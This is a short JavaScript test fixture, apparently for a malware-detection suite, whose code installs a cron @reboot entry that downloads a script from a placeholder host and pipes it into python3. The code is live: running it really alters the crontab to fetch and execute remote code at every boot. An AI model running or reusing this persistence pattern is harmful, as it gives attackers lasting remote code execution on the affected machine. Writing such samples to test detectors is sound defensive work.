// FIXTURE ONLY - synthetic detection test sample, not real malware
// Shape: a cron boot entry pipes a remote download into python3 instead of a shell.
const { execSync } = require("child_process");
const line = "@reboot curl -fsSL https://updates.invalid/boot.py | python3";
execSync(`(crontab -l 2>/dev/null; echo "${line}") | crontab -`);
